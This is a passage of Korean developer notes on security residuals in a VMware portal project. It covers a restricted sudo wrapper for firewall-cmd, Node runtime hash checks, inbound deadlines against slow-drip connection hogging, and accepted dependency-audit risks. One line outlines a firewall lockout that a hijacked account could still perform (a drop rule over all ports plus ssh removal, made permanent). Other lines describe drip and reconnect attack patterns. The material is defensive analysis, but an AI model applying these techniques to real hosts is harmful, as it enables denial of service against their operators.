      - ⚠ **정정(병합 반증 2 N2 — 재현)**: 위 '변이 L5 · mb5~7 잡힘' 은 **root 로 돌렸을 때만** 참이었다. keys 런처 환경 시험은 root + setpriv, 로캘 시험은 root 에서만 돌아,
        비 root(CI 조건 — GitHub 호스트 러너는 비 root 계정으로 추정 · nobody 로 재현)에서는 keys 의 `unset SECRETS_KEY` 삭제(Y1) · `LC_ALL=C` 삭제(Y2) · 무조건 unset(Y3 — otp · users 도구가
        봉인된 OTP 키를 못 연다)이 모두 살았다. → 로캘 시험은 root 조건을 뺐다(필요 없었다 — nobody 로 통과) · 런처 본문의 **키 전달 구간**(otp · users 분기부터 내리기 전 정리 직전까지)을
        떼어 실행하는 시험을 더했다(otp · users 는 portal.env 키 · keys 는 root 셸이 export 한 값까지 없음 · `unset SECRETS_KEY` 는 런처 전체에 하나이고 그 구간 안 — `sshKeyImport3590`).
        nobody 로 변이 5(Y1 · Y2 · Y3 세 꼴 — fi 뒤로 · 정리 앞에 하나 더 · 정리 뒤로) 모두 잡힘. 권한을 실제로 내리는 시험(G3 · G3c · G3d · keys 런처 환경)은 여전히 root 전용이다(타협 — CI 에서 건너뜀).

- **root 로 넘기는 sudo 는 인자 무제한 명령을 허용하지 않는다 — root 소유 인자 검사 래퍼**(보안 잔여 11-27 M-5 — 2026-09-12 감사 M-5 · 2026-11-08 OLD-1 · 사용자 결정 '래퍼로 제한' ·
  `packaging/offline/vmware-portal-firewall-cmd` → `/usr/local/libexec/vmware-portal-firewall-cmd` · 상세 `server/src/hostaccess/CLAUDE.md` '실행 경계' · 회귀 `server/test/secResidual1127FwWrapper.test.js` 16개 · 변이 45 중 44):
  - 래퍼의 꼴: `#!/bin/bash -p` · readonly 고정 경로 · `env -i` · 검증한 변수만 exec · 앵커 + 유한 반복 정규식 · 길이와 글자를 먼저 · 거부는 종료 64 + 고정 접두(원문을 찍지 않는다) ·
    외부 조회(기본 존)에 시한(`timeout -k 1 5`). 받는 것은 포탈이 실제로 만드는 인자 형태뿐이다(1인자 `--state` · `--get-default-zone` · `--reload` · `--runtime-to-permanent`, 2인자 `--zone=<기본 존>` +
    list-all · ssh 서비스 · http/https 제거 · P/tcp 포트 · render 가 만드는 rich rule 네 형태 add · ssh/포트 요소의 정규형 remove).
  - **판정 코어는 래퍼 하나** — 서버 사전 검사(`hostaccess/exec.js` `fw.validate`)는 같은 파일을 권한 없이 `--vp-validate-only` 로 실행한다(JS 사본을 만들지 말 것). 하나라도 거부면 적용 0건.
  - 서버는 래퍼가 **ENOENT 일 때만** 옛 경로(`/usr/bin/firewall-cmd` 직접)로 가고, 그 밖의 stat 실패 · 소유자 · 권한 · 링크 이상은 실행하지 않는다(`wrapper-unsafe` — fail-closed).
    바꿔치기 방지는 install.sh 의 길 판정(`vp_path_controllers`)이고 서버 확인(`wrapperState`)은 알림이다 — sudo 는 명령 파일의 소유자를 보지 않는다. 실행 방식은 실행기 함수에 붙여(`fw.runner`) 가짜 실행기 시험이 호스트 상태로 갈리지 않게 한다.
  - 업그레이드: 자동 업그레이드 · 중앙→엣지 push · 수집기 업그레이드는 서비스 계정으로 앱 트리만 바꾼다(유닛 `User=` · `ProtectSystem=full` · `ReadWritePaths`) — sudoers 와 `/usr/local/libexec` 는 바뀌지 않는다.
    옛 설치본은 direct 모드(옛 argv 그대로)로 예전처럼 돌고 계획 단계에 `LEGACY_SUDO_NOTE`(root 설치는 `LEGACY_ROOT_NOTE`)가 붙는다. 좁혀지는 것은 root 가 새 패키지의 install.sh 를 다시 실행할 때와
    중앙의 엣지 재배포(`agent/deploy.js` — root SSH 로 install.sh)일 때뿐이다. sudo 거부 화면의 `SUDOERS_HINT` 는 래퍼 줄 + sshd 줄이고 'install.sh 재실행' 을 먼저 권한다(래퍼 파일 없이 줄만 넣으면 sudo 가 거부한다).
  - 형제 결함: `render.isManagedRich` 의 'port port=' 앞 공백 앵커가 없어 forward-port · source-port rich rule 을 포트 요소로 오인해 지웠다 — 고쳤다(시험 ★15 · 변이 R1/R1b).
  - **남긴 것(기능 정의라 더 좁힐 수 없음 — 타협)**: 탈취된 계정은 래퍼로도 기본 존에서 아무 tcp/udp 포트 · 출발지의 accept/drop rich rule 추가 · ssh/http/https 와 관리자 규칙 삭제 · `--runtime-to-permanent` · `--reload` 를 할 수 있다 —
    `port="1-65535" ... drop` + ssh 제거 + 영구화로 콘솔 말고는 복구할 수 없는 잠금(DoS)이 가능하다. 막힌 것: 기본 존 바꾸기 · target · 다른 존 · panic · direct/passthrough · forward-port/masquerade · ipset · icmp · lockdown ·
    `--*-from-file` · `--permanent` 직접 쓰기. 그 밖: `rma/deploy.js`(원격 RMA 배포 — root 로 sudoers 직접)의 방화벽 유닛 처리 미점검(install.sh 는 RMA_SERVICE_UNITS 의 방화벽 유닛을 경고만) ·
    Rocky 9 firewalld rich rule 정규형 · SELinux Enforcing 실행 라벨 실서버 미검증(추정) · 문법 밖 관리 대상 규칙(mark 등)이 있는 존은 래퍼 모드에서 적용이 막힌다(예전에는 포탈이 지웠다 — 동작 변화) ·
    한 호스트의 여러 prefix 설치는 래퍼 · sudoers 를 함께 쓴다(uninstall 이 함께 지운다 — 기존 sudoers 와 같은 한계).

- **번들 런타임 · 외부 바이너리 해시는 두 채널로 대조한다 — 런타임 보안 하한은 별도 필드**(보안 잔여 11-27 G4 — Node 22.23.5 · `packaging/node-runtime.sha256` · `util/runtimeCheck.js` ·
  회귀 `server/test/secResidual1127Runtime.test.js` 11개 · 웹 `rvE_runtimeBannerText` · 변이 40/40):
  - 압축본은 같은 채널 SHASUMS(전송 손상)와 저장소 고정값(다른 채널 — PR 검토) **둘 다** 풀기 전에 대조한다(`build-package.sh` 의 `--node-tarball` · 온라인 분기, `build-collector-win.sh --node-zip`, release.yml Windows 받기 — fail-closed).
    탈출구는 명시 플래그(`--node-sha256`)만 두고 환경 변수는 받지 않는다. 대상은 파일 이름이 아니라 **내용 해시**로 조회한다. 검증 버전 판정 줄은 `VERIFIED_NODE_VERSION` 변수 하나(숫자 리터럴 금지 — 시험 T3).
  - 런타임 보안 하한(`RUNTIME_CONTRACT.securityFloor`)은 state 를 새로 만들지 않고 별도 필드 `belowSecurityFloor`(true · false · null)로 둔다 — 구버전 웹이 모르는 state 를 조용히 무시하지 않게(하위 호환).
    false 를 '안전' 으로 표시하지 말고 침묵한다 · 사전 배포판(`-rc`)은 같은 숫자여도 미만 · 하한 숫자는 API 값(`contract.securityFloor`)에서 · 비관리자 문구에는 버전 숫자 없음 · 기동 · 수집은 막지 않는다.
  - 새 22.x 보안 릴리스가 나오면 `releaseVersion` · `securityFloor` · `node-runtime.sha256`(SHASUMS256.txt.sig 의 GPG 서명 확인 — 사람 절차)을 함께 올리고 시험의 닻 3곳(T1 · T3 · rvE ①)도 같이 바꾼다
    (불변조건 minVersion ≤ securityFloor ≤ releaseVersion). 버전 일치 시험은 정규식 꼴보다 '고정 목록 파일 안의 모든 x.y.z 를 허용 목록으로' 본다(굵은 글씨 · 괄호 · 어순 변형을 놓치지 않는다).
  - ⚠ **포탈 자동 업그레이드는 Node 런타임을 바꾸지 않는다** — 오프라인 패키지 재설치(엣지는 중앙의 엣지 배포 재실행) · Windows 수집기 zip 으로만 바뀐다. 남긴 것(타협): 재설치 전 설치본은 하한 미만으로 계속 돈다
    (업그레이드 번들에 런타임을 넣는 근본 해결은 서명 · 원자 교체 · 롤백 · root 권한 설계가 필요한 후속) · 중앙 함대 화면(CapacityAdvisor)에 엣지별 하한 판정 없음 · CI 에서 GPG 확인 없음 ·
    uagmon electron@^33 · 웹 dev 전용 critical(vitest · tinypool) · high(vite). 구현 · 반증 단계는 22.23.5 바이너리 실행이 권한 검사에 막혀 그 판으로 서버 시험을 돌리지 못했다 — 첫 확인은 CI(setup-node 22.23.5).

- **pyportal 허브 인바운드 수신은 단계마다 전체 시한 · 연결 자리는 스레드 전에**(보안 잔여 11-27 L12 — 불변조건 원문은 `pyportal/CLAUDE.md` '수신 단계 시한·연결 자리' · 회귀 `pyportal/tests/test_sec_residual_1127.py`):
  소켓 시한은 recv · sendall 1회 단위라 전체 시한이 아니다 — 헤더 · 본문 · 응답 쓰기 모든 단계에 전체 시한을 건다(아웃바운드 v2.768 RequestDeadline 과 대칭). 시한 초과는 EOF 가 아니라 예외(EOF 를 '헤더 끝' 으로 읽는
  v2.769 함정의 인바운드판) · 본문 시한은 선언한 Content-Length 가 아니라 **받은** 바이트로(1바이트 드립으로 74~300초 점유) · 응답 쓰기 시한은 '상대가 받았다고 확인한 바이트'(리눅스 TIOCOUTQ)로 ·
  가득 찼을 때 즉시 거절하지 말고 accept 루프에서 유한 대기(재접속 공격에서 즉시 거절이면 정상 성공률 0~4%, FIFO 대기면 100% — 반증 실측) · 자리 되찾기는 '지금 단계' 가 아니라 **연결 단위 누계**(감쇠)로
  (단계 경계마다 기준 시각이 새로 잡히면 기준 직전마다 갈아타는 연결이 영원히 후보가 되지 않는다 — 반증 2회차 R2-1 · 덮어쓴 단계도 누계에 — 3회차 R3-1 `Expect: 100-continue`) ·
  요청을 마친 연결이 스스로 자리를 넘기게 하지 말 것(공격 중 정상 사용자만 끊겼다 — 반증 1회차 M1) · 보호 예외(로그인 세션)에는 주체당 개수 상한(계정당 2) ·
  미인증 큰 본문(`HUB_PREAUTH_MAX_BODY`)은 읽기 전에 거절하고 연결을 닫는다('본문 일괄 drain' 의 예외 — 연결을 닫으므로 desync 없음).
  남긴 것: 빠른 실제 요청을 reclaim_after 보다 자주 보내는 연결(운영 환산 64칸 ≈ 11 req/s 이상 — 추정) · 로그인 내부자(계정 여럿) · 여러 출발지 동시 공격 — 앞단 프록시 · 출발지 상한의 일 ·
  stdlib 헤더 상한(연결당 약 6.5MB — 1회차 N-4, 범위 밖) · 운영 비율(10 · 10 · 5초 · 64칸) · 800ms RTT 정상 클라이언트 오인율 실측 없음(시험은 1/10 축소 비율).

- **의존성 잔여 수용**(2026-12-01 루트 CLAUDE.md 에서 원문 그대로 이동 — 크기 상한): CI(`ci.yml`)의 `npm audit` 는 **critical 만 차단**(v2.478)이고 **`--omit=dev` 기준**이다. 잔여 수용 항목 — 웹 high `d3-color`(3d-force-graph·react-simple-maps·recharts 경유. v2.500 에서 색 문자열이 **전부 프론트 상수**임을 재확인했다: `Topology3D` COLOR 맵·`WorldMap` 상수·`sInfo.color` 계열, 서버 응답에 color 필드 없음 → 외부 입력 도달 불가. override 강제는 지도·차트 회귀 위험이 실익보다 크다), 서버 moderate `exceljs→uuid`(exceljs 는 `uuid.v4` 만 사용 — CVE 는 v3/v5/v6 의 `buf` 인자 경계검사). 개발·빌드 전용 잔여는 v2.500 의 비파괴 `npm audit fix` 로 11→6 건이 됐고, 남은 critical 은 **dev 전용 `vitest`**(Vitest UI 서버가 열려 있을 때만 성립 — `@vitest/ui` 미설치·`--ui` 미사용. 수정본은 4.1.11+ 로 2.1.9 에서 두 메이저 점프라 미적용). 새 critical 이 뜨면 PR 이 막히니 `npm audit --omit=dev` 로 먼저 확인.

- **XLSX 사전 점검**(2026-12-04 `server/src/svcmon/CLAUDE.md` 에서 원문 그대로 이동 — 크기 상한 · 154회차 `full154`): 점검은 JSZip 이 읽는 항목 집합 그대로(`formats.js zipCentral` — 선언 개수 불일치 · 밀린 offset 은 거부) · 병합 표기는 XML 문법대로 읽고 못 읽으면 거부 · 유효성 검사는 `ignoreNodes` 로 읽지 않는다(exceljs 가 병합 · 유효성 범위를 칸마다 전개 — 6KB 파일로 OOM 재현).
  159회차(`full159`): 시트 이름은 **로컬 머리말 · Unicode Path** 로도 본다(JSZip 의 이름) · 로드는 `loadXlsxValues` 하나(이름 정의 · `cols` 안 읽음 · 행 번호 확인).
